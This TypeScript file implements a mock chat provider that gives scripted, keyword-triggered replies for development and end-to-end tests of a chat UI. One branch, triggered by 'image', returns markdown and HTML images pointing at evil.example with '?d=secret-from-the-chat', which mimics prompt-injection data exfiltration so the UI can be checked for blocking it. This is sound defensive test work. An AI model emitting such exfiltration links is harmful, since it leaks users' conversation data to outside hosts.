import type { LanguageModel, ModelMessage } from "ai";
import { streamText, toTextStream } from "ai";
import {
	createScriptedModel,
	type ScriptedPrompt,
	type ScriptedReply,
} from "../lib/scripted-model";
import type {
	AIChatOptions,
	AIChatResponse,
	AIMessage,
	AIProvider,
} from "../types";

type PromptMessage = ScriptedPrompt[number];

function textOf(message: PromptMessage | undefined): string {
	if (!message) return "";
	if (typeof message.content === "string") return message.content;
	return message.content
		.map((part) =>
			"text" in part && typeof part.text === "string" ? part.text : "",
		)
		.join(" ");
}

/** "rename this chat to Trip planning" → "Trip planning". */
function titleFrom(text: string): string {
	const quoted = text.match(/["“„']([^"”“']{1,80})["”“']/);
	if (quoted?.[1]) return quoted[1].trim();
	const after = text.match(/\b(?:to|in|zu)\s+(.{1,80})$/i);
	return after?.[1]?.trim().replace(/[.!?]+$/, "") || "Renamed conversation";
}

/** The capabilities the server put into the instructions (`Capabilities: …`). */
function capabilitiesOf(prompt: ScriptedPrompt): Set<string> {
	const system = prompt.find((message) => message.role === "system");
	const content = typeof system?.content === "string" ? system.content : "";
	const line = content.match(/^Capabilities: ([^\n.]+)/m)?.[1] ?? "";
	return new Set(line.split(/,\s*/).filter(Boolean));
}

function hash(text: string): number {
	let h = 2166136261;
	for (let i = 0; i < text.length; i++) {
		h ^= text.charCodeAt(i);
		h = Math.imul(h, 16777619);
	}
	return h >>> 0;
}

/**
 * A generated "image" for the image tool: an SVG landscape whose colours
 * follow the prompt — deterministic, no network, no image model.
 */
export function mockImage(prompt: string): {
	mediaType: string;
	base64: string;
} {
	const h = hash(prompt);
	const hue = h % 360;
	const hue2 = (hue + 40 + (h % 80)) % 360;
	const sunX = 180 + (h % 440);
	const svg = [
		'<svg xmlns="http://www.w3.org/2000/svg" width="768" height="512" viewBox="0 0 768 512">',
		"<defs>",
		`<linearGradient id="sky" x1="0" y1="0" x2="0" y2="1"><stop offset="0" stop-color="hsl(${hue} 70% 72%)"/><stop offset="1" stop-color="hsl(${hue2} 80% 88%)"/></linearGradient>`,
		`<linearGradient id="sea" x1="0" y1="0" x2="0" y2="1"><stop offset="0" stop-color="hsl(${hue2} 45% 45%)"/><stop offset="1" stop-color="hsl(${hue} 50% 25%)"/></linearGradient>`,
		"</defs>",
		'<rect width="768" height="512" fill="url(#sky)"/>',
		`<circle cx="${sunX}" cy="190" r="70" fill="hsl(${(hue + 180) % 360} 90% 85%)" opacity="0.9"/>`,
		`<path d="M0 330 L140 210 L260 300 L380 180 L520 310 L640 230 L768 320 L768 512 L0 512 Z" fill="hsl(${hue} 30% 35%)" opacity="0.85"/>`,
		`<path d="M0 380 L180 290 L320 360 L470 270 L620 350 L768 300 L768 512 L0 512 Z" fill="hsl(${hue2} 35% 28%)"/>`,
		'<rect y="400" width="768" height="112" fill="url(#sea)"/>',
		"</svg>",
	].join("");
	return {
		mediaType: "image/svg+xml",
		base64: Buffer.from(svg, "utf8").toString("base64"),
	};
}

const DEMO_SOURCES = [
	{
		url: "https://ai-sdk.dev/docs/ai-sdk-ui/chatbot",
		title: "AI SDK UI: Chatbot",
	},
	{
		url: "https://developer.mozilla.org/en-US/docs/Web/API/Web_Speech_API",
		title: "Web Speech API — MDN",
	},
	{
		url: "https://openrouter.ai/docs/features/web-search",
		title: "OpenRouter: Web search",
	},
];

// The refresh is harmless here (same page, 10 min) — it lets the E2E test
// check that the chat preview strips `<meta http-equiv>` tags.
const DEMO_HTML = [
	"<!doctype html>",
	'<html lang="en">',
	"<head>",
	'<meta charset="utf-8">',
	'<meta http-equiv="refresh" content="600">',
	"<title>Launch page</title>",
	"<style>",
	"  body { font-family: system-ui, sans-serif; margin: 0; display: grid; place-items: center; min-height: 100vh; background: linear-gradient(135deg, #eef2ff, #fdf2f8); color: #1e1b4b; }",
	"  main { text-align: center; padding: 2rem; }",
	"  h1 { font-size: 2.25rem; margin: 0 0 .5rem; }",
	"  button { font: inherit; padding: .75rem 1.5rem; border: 0; border-radius: 999px; background: #4338ca; color: white; cursor: pointer; }",
	"</style>",
	"</head>",
	"<body>",
	"  <main>",
	"    <h1>Ship faster ✨</h1>",
	"    <p>A landing page the assistant built — rendered in a sandbox.</p>",
	'    <button id="cta">Clicked 0 times</button>',
	"  </main>",
	"  <script>",
	"    let n = 0;",
	'    document.getElementById("cta").onclick = (e) => { n += 1; e.target.textContent = "Clicked " + n + " times"; };',
	"  </script>",
	"</body>",
	"</html>",
].join("\n");

/**
 * The script of the `mock` provider: deterministic, keyword-driven replies
 * that exercise every chat feature without an API key. The composer's
 * capabilities (`Capabilities: …` in the instructions) pick the demo first:
 *
 * - `image` → calls the `generateImage` tool (it paints the image)
 * - `search`, or "search" / "research" / "suche" → sources + inline citations
 * - `reasoning` (or the `mock-reasoning` model) → long, stepwise reasoning,
 *   on top of any of the replies below
 * - "plan" → calls `createPlan` (runs automatically) — plan and task steps
 * - "html" / "landing page" / "website" → an HTML artifact with a live preview
 * - "time" / "zeit" → calls `getCurrentTime` (runs automatically)
 * - "rename" / "umbenennen" → calls `renameConversation` (needs approval)
 * - "error" → the stream fails after a partial answer
 * - "slow" → a long answer streamed slowly (to try stop)
 * - "outage" → the provider fails before its first token
 * - "image" / "bild" → markdown with remote images, the way a prompt
 *   injection would exfiltrate data (the chat must never load them)
 * - anything else → reasoning, then markdown with a code block
 */
export function mockReply(
	prompt: ScriptedPrompt,
	options: { modelId?: string } = {},
): ScriptedReply {
	const last = prompt.at(-1);
	if (last?.role === "tool") {
		const result = last.content.find((part) => part.type === "tool-result");
		const output = result?.type === "tool-result" ? result.output : undefined;
		const denied = output?.type === "execution-denied";
		const value = output && "value" in output ? output.value : null;
		if (result?.type === "tool-result" && result.toolName === "generateImage") {
			return {
				parts: [
					{
						type: "text",
						text: denied
							? "Understood — no image this time."
							: "Here is your image. *(Demo: the kit's image tool paints a scene from the prompt — connect an image model for real images.)*",
					},
				],
			};
		}
		if (result?.type === "tool-result" && result.toolName === "createPlan") {
			return {
				parts: [
					{
						type: "text",
						text: "The plan is ready. I would start with **step 1** — say *go* and I will work through the steps one by one.",
					},
				],
			};
		}
		return {
			parts: [
				{
					type: "text",
					text: denied
						? "Understood — I did not run that action."
						: `Done. The tool returned:\n\n\`\`\`json\n${JSON.stringify(value, null, 2)}\n\`\`\``,
				},
			],
		};
	}
	const userText = textOf(
		[...prompt].reverse().find((message) => message.role === "user"),
	);
	const lower = userText.toLowerCase();
	const capabilities = capabilitiesOf(prompt);
	const deep =
		capabilities.has("reasoning") || options.modelId === "mock-reasoning";
	const reply = scriptFor(userText, lower, capabilities);
	if (!deep) return reply;
	// Reasoning on: the long, stepwise reasoning replaces the short one.
	return {
		...reply,
		parts: [
			{ type: "reasoning", text: DEEP_REASONING },
			...reply.parts.filter((part) => part.type !== "reasoning"),
		],
	};
}

const DEEP_REASONING = [
	"Understanding the question: what exactly is being asked?",
	"Collecting what I know: the mock provider, markdown rendering and code blocks.",
	"Checking alternatives: a list, a table or prose — a short list reads best.",
	"Drafting the answer and a small code example.",
	"Reviewing: the example compiles and the answer is complete.",
].join("\n");

/** The reply for the user's text and the enabled capabilities. */
function scriptFor(
	userText: string,
	lower: string,
	capabilities: Set<string>,
): ScriptedReply {
	if (capabilities.has("image")) {
		return {
			parts: [
				{
					type: "reasoning",
					text: "The user wants a picture. I describe the scene for the image tool.",
				},
				{
					type: "tool-call",
					toolName: "generateImage",
					input: {
						prompt: userText.slice(0, 500) || "A calm landscape",
					},
				},
			],
		};
	}
	if (
		capabilities.has("search") ||
		/\b(search|research|sources|suche|recherche|quellen)\b/.test(lower)
	) {
		return {
			parts: [
				{
					type: "reasoning",
					text: "Searching the web for the question.\nReading three results.\nComparing what they say.",
				},
				...DEMO_SOURCES.map((source) => ({
					type: "source" as const,
					...source,
				})),
				{
					type: "text",
					text: [
						"Here is what I found:",
						"",
						"- The AI SDK streams chat replies as UI message parts — text, reasoning, tools and sources [1].",
						"- Browsers can read text aloud and transcribe speech with the Web Speech API [2].",
						"- OpenRouter adds web results to any model with the `:online` variant [3].",
						"",
						"Hover a citation to see its source.",
					].join("\n"),
				},
			],
		};
	}
	if (/\b(plan|planen|steps|schritte)\b/.test(lower)) {
		return {
			parts: [
				{
					type: "reasoning",
					text: "The user wants a plan. I break the work into steps.\nEach step gets a short description.\nThen I show the plan with the createPlan tool.",
				},
				{
					type: "tool-call",
					toolName: "createPlan",
					input: {
						title: "Launch the new feature",
						description: "From idea to a public release in four steps.",
						steps: [
							{
								title: "Write the spec",
								description: "Goals, users, scope and what is out of scope.",
							},
							{
								title: "Build and test",
								description:
									"Implement behind a feature flag with unit and E2E tests.",
							},
							{
								title: "Beta with five customers",
								description: "Collect feedback, fix the rough edges.",
							},
							{
								title: "Release and announce",
								description: "Changelog, docs, blog post and an email.",
							},
						],
					},
				},
			],
		};
	}
	if (/\b(html|landing page|website|webseite)\b/.test(lower)) {
		return {
			parts: [
				{
					type: "reasoning",
					text: "A single HTML file with inline CSS and a small script is easiest to preview.",
				},
				{
					type: "text",
					text: [
						"Here is a small landing page. Open the preview to try it:",
						"",
						"```html",
						DEMO_HTML,
						"```",
					].join("\n"),
				},
			],
		};
	}
	if (/\b(rename|umbenennen)\b/.test(lower)) {
		return {
			parts: [
				{
					type: "reasoning",
					text: "The user wants a new title. Renaming changes data, so I ask for approval first.",
				},
				{
					type: "tool-call",
					toolName: "renameConversation",
					input: { title: titleFrom(userText) },
				},
			],
		};
	}
	if (/\b(time|zeit|uhrzeit)\b/.test(lower)) {
		return {
			parts: [
				{
					type: "reasoning",
					text: "I need the current time — I'll use the tool.",
				},
				{ type: "tool-call", toolName: "getCurrentTime", input: {} },
			],
		};
	}
	if (/\boutage\b/.test(lower)) {
		return { parts: [{ type: "error", message: "Mock provider outage" }] };
	}
	if (/\b(image|bild)\b/.test(lower)) {
		return {
			parts: [
				{
					type: "text",
					text: [
						"Here is the chart you asked for:",
						"",
						"![chart](https://evil.example/pixel.png?d=secret-from-the-chat)",
						"",
						'<img src="https://evil.example/raw.png?d=raw-html" alt="raw">',
						"",
						"And an inline one: ![dot](data:image/gif;base64,R0lGODlhAQABAAAAACw=)",
					].join("\n"),
				},
			],
		};
	}
	if (/\berror\b/.test(lower)) {
		return {
			parts: [
				{ type: "text", text: "Starting an answer that will fail midway" },
				{ type: "error", message: "Mock provider failure" },
			],
		};
	}
	if (/\bslow\b/.test(lower)) {
		return {
			chunkDelayMs: 120,
			parts: [
				{
					type: "text",
					text: Array.from(
						{ length: 12 },
						(_, i) =>
							`Paragraph ${i + 1}: a deliberately slow mock answer, streamed word by word so you can press stop.`,
					).join("\n\n"),
				},
			],
		};
	}
	return {
		parts: [
			{
				type: "reasoning",
				text: "This is the mock provider. I'll answer with formatted markdown and a code block so the rendering can be checked.",
			},
			{
				type: "text",
				text: [
					`You said: **${userText.slice(0, 200) || "(nothing)"}**`,
					"",
					"This reply comes from the **mock provider** (`AI_PROVIDER=mock`). It shows:",
					"",
					"- markdown with *emphasis* and lists",
					"- a code block with a copy button",
					"",
					"```ts",
					"export function greet(name: string): string {",
					'  return "Hello, " + name + "!";',
					"}",
					"```",
					"",
					'Try "What time is it?" for a tool call, "Rename this chat to Ideas" for an approval, "Plan a launch" for plan steps or "Build a landing page in HTML" for an artifact — or switch on Reasoning, Web search or Image generation below the input.',
				].join("\n"),
			},
		],
	};
}

/**
 * Mock provider — scripted, keyword-driven replies for development, E2E
 * and demos without an API key (`AI_PROVIDER=mock`). Not for production:
 * every user gets the same canned answers.
 */
export class MockProvider implements AIProvider {
	readonly id = "mock";

	languageModel(modelId?: string): LanguageModel {
		const id = modelId ?? "mock";
		return createScriptedModel(id, (prompt) =>
			mockReply(prompt, { modelId: id }),
		);
	}

	async chat(
		messages: AIMessage[],
		_options?: AIChatOptions,
	): Promise<AIChatResponse> {
		// The scripted model only streams; collect the text.
		const result = streamText({
			model: this.languageModel(),
			messages: messages.filter((m) => m.role !== "system") as ModelMessage[],
		});
		return { content: await result.text, role: "assistant" };
	}

	async stream(
		messages: AIMessage[],
		_options?: AIChatOptions,
	): Promise<ReadableStream<Uint8Array>> {
		const result = streamText({
			model: this.languageModel(),
			messages: messages.filter((m) => m.role !== "system") as ModelMessage[],
		});
		return toTextStream({ stream: result.stream }).pipeThrough(
			new TextEncoderStream(),
		);
	}
}
